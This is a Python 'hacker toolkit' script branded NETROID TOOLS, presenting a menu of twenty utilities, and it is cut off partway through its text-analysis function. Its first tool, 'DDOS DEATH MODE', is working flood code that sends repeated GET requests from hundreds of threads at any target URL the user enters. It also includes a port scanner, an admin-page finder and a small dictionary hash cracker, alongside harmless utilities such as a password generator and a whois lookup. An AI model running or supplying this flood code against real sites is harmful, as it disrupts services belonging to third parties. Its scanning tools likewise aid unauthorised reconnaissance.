#!/usr/bin/env python3
"""
███╗   ██╗███████╗████████╗██████╗  ██████╗ ██╗██████╗
████╗  ██║██╔════╝╚══██╔══╝██╔══██╗██╔══██╗██║██╔══██╗
██╔██╗ ██║█████╗     ██║   ██████╔╝██║  ██║██║██║  ██║
██║╚████║██╔══╝     ██║   ██╔══██╗██║  ██║██║██║  ██║
██║ ╚███║███████╗   ██║   ██║  ██║╚█████╔╝██║██████╔╝
╚═╝  ╚══╝╚══════╝   ╚═╝   ╚═╝  ╚═╝ ╚════╝ ╚═╝╚═════╝
            N E T R O I D   T O O L S
            O W N E R :   K K R O
"""
import os
import sys
import time
import socket
import requests
import threading
import random
import hashlib
import json
import re
import base64
import platform
from datetime import datetime

# ========== CLEAR SCREEN ==========
def clear():
    os.system('clear' if os.name == 'posix' else 'cls')

# ========== BIG BANNER ==========
def banner():
    clear()
    print("""\033[1;32m
███╗   ██╗███████╗████████╗██████╗  ██████╗ ██╗██████╗
████╗  ██║██╔════╝╚══██╔══╝██╔══██╗██╔══██╗██║██╔══██╗
██╔██╗ ██║█████╗     ██║   ██████╔╝██║  ██║██║██║  ██║
██║╚████║██╔══╝     ██║   ██╔══██╗██║  ██║██║██║  ██║
██║ ╚███║███████╗   ██║   ██║  ██║╚█████╔╝██║██████╔╝
╚═╝  ╚══╝╚══════╝   ╚═╝   ╚═╝  ╚═╝ ╚════╝ ╚═╝╚═════╝
\033[1;36m
╔══════════════════════════════════════════════════════╗
║                 N E T R O I D   T O O L S            ║
║                  O W N E R :   K K R O               ║
║                 V E R S I O N :   9 0 0 0            ║
╚══════════════════════════════════════════════════════╝\033[0m
""")

# ========== MAIN MENU ==========
def show_menu():
    banner()
    print("""\033[1;33m
╔══════════════════════════════════════════════════════╗
║                   M A I N   M E N U                  ║
╠══════════════════════════════════════════════════════╣
║ \033[1;32m[01] ⚡ DDOS DEATH MODE                  \033[1;33m║
║ \033[1;32m[02] 🔍 ADVANCED PORT SCANNER           \033[1;33m║
║ \033[1;32m[03] 🛡️  WEB VULN SCANNER               \033[1;33m║
║ \033[1;32m[04] 🔓 SMART HASH CRACKER              \033[1;33m║
║ \033[1;32m[05] 🌍 IP INFO + PORT SCAN             \033[1;33m║
║ \033[1;32m[06] 📧 EMAIL VALIDATOR & VERIFIER      \033[1;33m║
║ \033[1;32m[07] 🔢 PHONE NUMBER ANALYZER           \033[1;33m║
║ \033[1;32m[08] 🔐 PASSWORD STRENGTH TESTER        \033[1;33m║
║ \033[1;32m[09] 📁 ADMIN PAGE FINDER               \033[1;33m║
║ \033[1;32m[10] 🕵️  WHOIS LOOKUP TOOL              \033[1;33m║
║ \033[1;32m[11] 🧠 ENCODE/DECODE TOOL              \033[1;33m║
║ \033[1;32m[12] 📊 NETWORK INFO TOOL               \033[1;33m║
║ \033[1;32m[13] 🔧 SYSTEM INFO TOOL                \033[1;33m║
║ \033[1;32m[14] 🎲 RANDOM PASSWORD GENERATOR       \033[1;33m║
║ \033[1;32m[15] 📝 TEXT ANALYSIS TOOL              \033[1;33m║
║ \033[1;32m[16] 🧮 HASH GENERATOR                  \033[1;33m║
║ \033[1;32m[17] 🔗 URL SHORTENER/EXPANDER          \033[1;33m║
║ \033[1;32m[18] 🌐 WEBSITE INFO GRABBER            \033[1;33m║
║ \033[1;32m[19] 🚀 SPEED TEST TOOL                 \033[1;33m║
║ \033[1;32m[20] ⚙️  ADVANCED SETTINGS               \033[1;33m║
╠══════════════════════════════════════════════════════╣
║ \033[1;31m[99] 🔄 UPDATE         [00] ❌ EXIT      \033[1;33m║
╚══════════════════════════════════════════════════════╝\033[0m
""")
    try:
        choice = input("\n\033[1;35m[NETROID]\033[1;37m Select option ➜ \033[0m")
        return choice.strip()
    except:
        return "00"

# ========== TOOL 1: DDOS DEATH MODE ==========
def tool1_ddos():
    banner()
    print("\033[1;31m" + "═"*60 + "\033[0m")
    print("\033[1;33m              ⚡ DDOS DEATH MODE ⚡\033[0m")
    print("\033[1;31m" + "═"*60 + "\033[0m")
    
    target = input("\n\033[1;37m[?] Target URL: \033[0m")
    if not target.startswith(('http://', 'https://')):
        target = 'http://' + target
    
    threads = input("[?] Threads (500): ")
    threads = int(threads) if threads.isdigit() else 500
    
    duration = input("[?] Duration (seconds): ")
    duration = int(duration) if duration.isdigit() else 30
    
    print(f"\n\033[1;32m[+] Target: {target}")
    print(f"[+] Threads: {threads}")
    print(f"[+] Duration: {duration}s\033[0m")
    
    confirm = input("\n\033[1;31m[!] Start attack? (y/n): \033[0m")
    if confirm.lower() != 'y':
        return
    
    print("\n\033[1;33m[+] Starting attack...\033[0m")
    
    attack_count = 0
    stop_flag = False
    
    def attack():
        nonlocal attack_count
        headers = {'User-Agent': 'Mozilla/5.0'}
        while not stop_flag:
            try:
                requests.get(target, headers=headers, timeout=2)
                attack_count += 1
            except:
                pass
    
    thread_list = []
    for i in range(threads):
        t = threading.Thread(target=attack)
        t.daemon = True
        thread_list.append(t)
        t.start()
    
    start_time = time.time()
    try:
        while time.time() - start_time < duration:
            elapsed = int(time.time() - start_time)
            print(f"\033[1;36m[*] Time: {elapsed}s | Requests: {attack_count}\033[0m", end='\r')
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n\033[1;33m[!] Stopped\033[0m")
    
    stop_flag = True
    time.sleep(1)
    
    print(f"\n\033[1;32m[+] Attack finished!")
    print(f"[+] Total requests: {attack_count}")
    input("\n\033[1;37mPress Enter...\033[0m")

# ========== TOOL 2: ADVANCED PORT SCANNER ==========
def tool2_portscan():
    banner()
    print("\033[1;31m" + "═"*60 + "\033[0m")
    print("\033[1;33m           🔍 ADVANCED PORT SCANNER\033[0m")
    print("\033[1;31m" + "═"*60 + "\033[0m")
    
    target = input("\n\033[1;37m[?] Target IP/Hostname: \033[0m")
    
    try:
        ip = socket.gethostbyname(target)
        print(f"\033[1;32m[+] Resolved: {ip}\033[0m")
    except:
        ip = target
    
    # Predefined port ranges
    print("\n\033[1;33m[?] Scan type:")
    print("    1. Quick scan (top 100 ports)")
    print("    2. Full scan (1-1000)")
    print("    3. Custom range")
    
    scan_type = input("\n\033[1;37mChoice: \033[0m")
    
    if scan_type == '1':
        ports = [21,22,23,25,53,80,110,111,135,139,143,443,445,993,995,1723,3306,3389,5900,8080]
    elif scan_type == '2':
        ports = range(1, 1001)
    else:
        start = input("Start port: ")
        end = input("End port: ")
        ports = range(int(start), int(end)+1)
    
    print(f"\n\033[1;33m[+] Scanning {ip}...\033[0m")
    
    open_ports = []
    for port in ports:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(0.5)
            result = sock.connect_ex((ip, port))
            if result == 0:
                open_ports.append(port)
                print(f"\033[1;32m[+] Port {port}: OPEN\033[0m")
            sock.close()
        except:
            pass
    
    print(f"\n\033[1;32m[+] Found {len(open_ports)} open ports")
    input("\n\033[1;37mPress Enter...\033[0m")

# ========== TOOL 3: WEB VULN SCANNER ==========
def tool3_webvuln():
    banner()
    print("\033[1;31m" + "═"*60 + "\033[0m")
    print("\033[1;33m           🛡️ WEB VULNERABILITY SCANNER\033[0m")
    print("\033[1;31m" + "═"*60 + "\033[0m")
    
    url = input("\n\033[1;37m[?] Target URL: \033[0m")
    if not url.startswith('http'):
        url = 'http://' + url
    
    print(f"\n\033[1;33m[+] Scanning {url}...\033[0m")
    
    try:
        response = requests.get(url, timeout=10)
        print(f"\033[1;32m[+] Server: {response.headers.get('Server', 'Unknown')}")
        print(f"[+] Status: {response.status_code}")
        
        # Check common vulnerabilities
        if "'" in url:
            print("\033[1;33m[!] Possible SQL injection vulnerability")
        if "<script>" in url:
            print("[!] Possible XSS vulnerability")
        
        print("\033[1;32m[+] Scan completed!")
    except:
        print("\033[1;31m[!] Cannot connect to target")
    
    input("\n\033[1;37mPress Enter...\033[0m")

# ========== TOOL 4: SMART HASH CRACKER ==========
def tool4_hashcrack():
    banner()
    print("\033[1;31m" + "═"*60 + "\033[0m")
    print("\033[1;33m              🔓 SMART HASH CRACKER\033[0m")
    print("\033[1;31m" + "═"*60 + "\033[0m")
    
    hash_input = input("\n\033[1;37m[?] Enter hash: \033[0m")
    
    # Detect hash type by length
    hash_length = len(hash_input)
    if hash_length == 32:
        hash_type = "MD5"
        hash_func = hashlib.md5
    elif hash_length == 40:
        hash_type = "SHA1"
        hash_func = hashlib.sha1
    elif hash_length == 64:
        hash_type = "SHA256"
        hash_func = hashlib.sha256
    else:
        hash_type = "Unknown"
        hash_func = hashlib.md5
    
    print(f"\033[1;32m[+] Detected: {hash_type} hash\033[0m")
    
    # Try common passwords
    common = ['password', '123456', 'admin', 'qwerty', 'letmein']
    
    for pwd in common:
        if hash_func(pwd.encode()).hexdigest() == hash_input:
            print(f"\033[1;32m[+] CRACKED! Password: {pwd}\033[0m")
            input("\nPress Enter...")
            return
    
    print("\033[1;31m[!] Hash not found in common passwords")
    input("\n\033[1;37mPress Enter...\033[0m")

# ========== TOOL 5: IP INFO + PORT SCAN ==========
def tool5_ipinfo():
    banner()
    print("\033[1;31m" + "═"*60 + "\033[0m")
    print("\033[1;33m           🌍 IP INFO + PORT SCAN\033[0m")
    print("\033[1;31m" + "═"*60 + "\033[0m")
    
    ip = input("\n\033[1;37m[?] IP address: \033[0m")
    if not ip:
        ip = requests.get('https://api.ipify.org').text
        print(f"\033[1;32m[+] Your IP: {ip}\033[0m")
    
    try:
        response = requests.get(f'http://ip-api.com/json/{ip}')
        data = response.json()
        
        print(f"\n\033[1;32m[+] IP Information:")
        print(f"    Country: {data.get('country', 'N/A')}")
        print(f"    City: {data.get('city', 'N/A')}")
        print(f"    ISP: {data.get('isp', 'N/A')}")
        print(f"    Org: {data.get('org', 'N/A')}")
    except:
        print("\033[1;31m[!] Could not fetch IP info")
    
    # Quick port scan
    scan = input("\n\033[1;37m[?] Quick port scan? (y/n): \033[0m")
    if scan.lower() == 'y':
        print("\033[1;33m[+] Scanning common ports...\033[0m")
        ports = [80, 443, 22, 21, 25]
        for port in ports:
            try:
                sock = socket.socket()
                sock.settimeout(1)
                result = sock.connect_ex((ip, port))
                if result == 0:
                    print(f"\033[1;32m[+] Port {port}: OPEN\033[0m")
                sock.close()
            except:
                pass
    
    input("\n\033[1;37mPress Enter...\033[0m")

# ========== TOOL 6: EMAIL VALIDATOR ==========
def tool6_email():
    banner()
    print("\033[1;31m" + "═"*60 + "\033[0m")
    print("\033[1;33m           📧 EMAIL VALIDATOR & VERIFIER\033[0m")
    print("\033[1;31m" + "═"*60 + "\033[0m")
    
    email = input("\n\033[1;37m[?] Enter email: \033[0m")
    
    # Basic email validation
    pattern = r'^[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}$'
    
    if re.match(pattern, email):
        print("\033[1;32m[+] Email format: VALID")
        
        # Extract domain
        domain = email.split('@')[1]
        print(f"[+] Domain: {domain}")
        
        # Check common domains
        common_domains = ['gmail.com', 'yahoo.com', 'outlook.com', 'hotmail.com']
        if domain in common_domains:
            print("[+] Common email provider")
        else:
            print("[+] Custom/private domain")
    else:
        print("\033[1;31m[!] Invalid email format")
    
    input("\n\033[1;37mPress Enter...\033[0m")

# ========== TOOL 7: PHONE NUMBER ANALYZER ==========
def tool7_phone():
    banner()
    print("\033[1;31m" + "═"*60 + "\033[0m")
    print("\033[1;33m           🔢 PHONE NUMBER ANALYZER\033[0m")
    print("\033[1;31m" + "═"*60 + "\033[0m")
    
    phone = input("\n\033[1;37m[?] Enter phone number: \033[0m")
    
    # Clean number
    digits = ''.join(filter(str.isdigit, phone))
    
    if len(digits) >= 10:
        print("\033[1;32m[+] Phone analysis:")
        print(f"    Digits: {digits}")
        print(f"    Length: {len(digits)} digits")
        
        # Country code detection (basic)
        if digits.startswith('1'):
            print("    Possible country: USA/Canada")
        elif digits.startswith('44'):
            print("    Possible country: UK")
        elif digits.startswith('62'):
            print("    Possible country: Indonesia")
        elif digits.startswith('91'):
            print("    Possible country: India")
        else:
            print("    Country: Unknown")
    else:
        print("\033[1;31m[!] Invalid phone number")
    
    input("\n\033[1;37mPress Enter...\033[0m")

# ========== TOOL 8: PASSWORD STRENGTH TESTER ==========
def tool8_password():
    banner()
    print("\033[1;31m" + "═"*60 + "\033[0m")
    print("\033[1;33m           🔐 PASSWORD STRENGTH TESTER\033[0m")
    print("\033[1;31m" + "═"*60 + "\033[0m")
    
    password = input("\n\033[1;37m[?] Enter password: \033[0m")
    
    score = 0
    feedback = []
    
    # Length check
    if len(password) >= 8:
        score += 1
    else:
        feedback.append("❌ Too short (min 8 chars)")
    
    # Upper & lower case
    if any(c.isupper() for c in password) and any(c.islower() for c in password):
        score += 1
    else:
        feedback.append("❌ Need both upper & lower case")
    
    # Digits
    if any(c.isdigit() for c in password):
        score += 1
    else:
        feedback.append("❌ Add numbers")
    
    # Special chars
    if any(not c.isalnum() for c in password):
        score += 1
    else:
        feedback.append("❌ Add special characters")
    
    # Strength rating
    print(f"\n\033[1;32m[+] Password strength: {score}/4")
    
    if score == 4:
        print("[+] Strength: EXCELLENT 🔥")
    elif score == 3:
        print("[+] Strength: GOOD 👍")
    elif score == 2:
        print("[+] Strength: WEAK ⚠️")
    else:
        print("[+] Strength: POOR ❌")
    
    if feedback:
        print("\n[!] Suggestions:")
        for item in feedback:
            print(f"    {item}")
    
    input("\n\033[1;37mPress Enter...\033[0m")

# ========== TOOL 9: ADMIN PAGE FINDER ==========
def tool9_admin():
    banner()
    print("\033[1;31m" + "═"*60 + "\033[0m")
    print("\033[1;33m           📁 ADMIN PAGE FINDER\033[0m")
    print("\033[1;31m" + "═"*60 + "\033[0m")
    
    url = input("\n\033[1;37m[?] Website URL: \033[0m")
    if not url.startswith('http'):
        url = 'http://' + url
    
    admin_paths = [
        '/admin', '/wp-admin', '/administrator', 
        '/login', '/admin.php', '/dashboard',
        '/panel', '/cp', '/controlpanel'
    ]
    
    print("\n\033[1;33m[+] Checking admin pages...\033[0m")
    
    found = []
    for path in admin_paths:
        try:
            target = url.rstrip('/') + path
            response = requests.get(target, timeout=5)
            if response.status_code == 200:
                found.append(target)
                print(f"\033[1;32m[+] Found: {target}\033[0m")
        except:
            pass
    
    if found:
        print(f"\n\033[1;32m[+] Found {len(found)} admin pages")
    else:
        print("\n\033[1;31m[!] No admin pages found")
    
    input("\n\033[1;37mPress Enter...\033[0m")

# ========== TOOL 10: WHOIS LOOKUP ==========
def tool10_whois():
    banner()
    print("\033[1;31m" + "═"*60 + "\033[0m")
    print("\033[1;33m           🕵️  WHOIS LOOKUP TOOL\033[0m")
    print("\033[1;31m" + "═"*60 + "\033[0m")
    
    domain = input("\n\033[1;37m[?] Enter domain: \033[0m")
    
    try:
        # Simple whois using socket
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect(("whois.iana.org", 43))
        s.send(f"{domain}\r\n".encode())
        response = s.recv(4096).decode()
        s.close()
        
        print("\n\033[1;32m[+] WHOIS Information:")
        print(response[:500])  # Show first 500 chars
    except:
        print("\033[1;31m[!] WHOIS lookup failed")
    
    input("\n\033[1;37mPress Enter...\033[0m")

# ========== TOOL 11: ENCODE/DECODE TOOL ==========
def tool11_encode():
    banner()
    print("\033[1;31m" + "═"*60 + "\033[0m")
    print("\033[1;33m           🧠 ENCODE/DECODE TOOL\033[0m")
    print("\033[1;31m" + "═"*60 + "\033[0m")
    
    print("\n\033[1;37m[?] Select operation:")
    print("    1. Encode to Base64")
    print("    2. Decode from Base64")
    print("    3. Encode to MD5")
    
    choice = input("\n\033[1;37mChoice: \033[0m")
    
    text = input("\n[?] Enter text: \033[0m")
    
    if choice == '1':
        encoded = base64.b64encode(text.encode()).decode()
        print(f"\n\033[1;32m[+] Base64: {encoded}")
    elif choice == '2':
        try:
            decoded = base64.b64decode(text.encode()).decode()
            print(f"\n\033[1;32m[+] Decoded: {decoded}")
        except:
            print("\033[1;31m[!] Invalid Base64")
    elif choice == '3':
        hashed = hashlib.md5(text.encode()).hexdigest()
        print(f"\n\033[1;32m[+] MD5: {hashed}")
    
    input("\n\033[1;37mPress Enter...\033[0m")

# ========== TOOL 12: NETWORK INFO ==========
def tool12_network():
    banner()
    print("\033[1;31m" + "═"*60 + "\033[0m")
    print("\033[1;33m           📊 NETWORK INFO TOOL\033[0m")
    print("\033[1;31m" + "═"*60 + "\033[0m")
    
    print("\n\033[1;32m[+] Network Information:\033[0m")
    
    try:
        # Get hostname
        hostname = socket.gethostname()
        print(f"    Hostname: {hostname}")
        
        # Try to get local IP
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        local_ip = s.getsockname()[0]
        s.close()
        print(f"    Local IP: {local_ip}")
        
        # Get public IP
        public_ip = requests.get('https://api.ipify.org').text
        print(f"    Public IP: {public_ip}")
    except:
        print("    [Error getting network info]")
    
    input("\n\033[1;37mPress Enter...\033[0m")

# ========== TOOL 13: SYSTEM INFO ==========
def tool13_system():
    banner()
    print("\033[1;31m" + "═"*60 + "\033[0m")
    print("\033[1;33m           🔧 SYSTEM INFO TOOL\033[0m")
    print("\033[1;31m" + "═"*60 + "\033[0m")
    
    print("\n\033[1;32m[+] System Information:\033[0m")
    
    print(f"    System: {platform.system()}")
    print(f"    Release: {platform.release()}")
    print(f"    Machine: {platform.machine()}")
    print(f"    Python: {platform.python_version()}")
    print(f"    Processor: {platform.processor()}")
    
    input("\n\033[1;37mPress Enter...\033[0m")

# ========== TOOL 14: PASSWORD GENERATOR ==========
def tool14_password_gen():
    banner()
    print("\033[1;31m" + "═"*60 + "\033[0m")
    print("\033[1;33m           🎲 RANDOM PASSWORD GENERATOR\033[0m")
    print("\033[1;31m" + "═"*60 + "\033[0m")
    
    length = input("\n\033[1;37m[?] Password length (12): \033[0m")
    length = int(length) if length.isdigit() else 12
    
    print("\n\033[1;33m[?] Include:")
    print("    1. Letters only")
    print("    2. Letters + numbers")
    print("    3. Letters + numbers + symbols")
    
    choice = input("\n\033[1;37mChoice: \033[0m")
    
    import string
    if choice == '1':
        chars = string.ascii_letters
    elif choice == '2':
        chars = string.ascii_letters + string.digits
    else:
        chars = string.ascii_letters + string.digits + "!@#$%^&*"
    
    password = ''.join(random.choice(chars) for _ in range(length))
    
    print(f"\n\033[1;32m[+] Generated password: {password}")
    print(f"[+] Length: {len(password)} characters")
    
    input("\n\033[1;37mPress Enter...\033[0m")

# ========== TOOL 15: TEXT ANALYSIS ==========
def tool15_text():
    banner()
    print("\033[1;31m" + "═"*60 + "\033[0m")
    print("\033[1;33m           📝 TEXT ANALYSIS TOOL\033[0m")
    print("\033[1;31m" + "═"*60 + "\033[0m")
    
   